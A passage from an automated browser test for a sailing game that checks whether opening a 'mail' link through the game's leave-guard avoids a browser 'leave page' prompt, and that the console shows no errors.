  await page.waitForFunction(() => window.__ready || window.__error, null, { timeout: 300000, polling: 500 });
  await ev(() => { const m = window.__game.hud.menu; m._go('captain'); m._start(); });
  await page.waitForFunction(() => window.__game.mode === 'sail', null, { timeout: 60000, polling: 250 });
  await page.mouse.click(683, 300); await page.waitForTimeout(500);
  const url0 = page.url(), before = dialogs.length;
  // a real click (a user gesture, as in the share sheet) on a test button wired like “Open my mail”
  const gestureLink = how => ev(([u, how]) => {
    const b = document.createElement('button'); b.id = 'tmp-mail'; b.className = 'interactive'; b.style.cssText = 'position:fixed;left:0;top:0;z-index:999;width:40px;height:40px';
    b.addEventListener('click', () => { b.remove(); if (how === 'guard') window.__game.leaveGuard.external(u); else location.href = u; });
    document.body.appendChild(b);
  }, [mailtoUrl({ captain: 'Test' }), how]).then(() => page.click('#tmp-mail', { timeout: 30000 })).catch(() => {});
  await gestureLink('guard');
  await page.waitForTimeout(2500);
  check('mail link in a game (?guard=1): no “leave” question, the game stays', dialogs.length === before && page.url() === url0 && (await ev(() => !!window.__game && window.__game.mode === 'sail').catch(() => false)), `dialogs ${dialogs.length - before}`);

  // for the record: the same link without the guard's help (does this browser ask before a mailto: navigation?)
  const b2 = dialogs.length;
  await gestureLink('plain');
  await page.waitForTimeout(2500);
  console.log(`info  plain mailto: navigation in a game, without external(): ${dialogs.length - b2} confirmation(s) from this browser`);
  check('zero console errors', errors.length === 0, errors.slice(0, 5).join(' | '));
  await browser.close();
}
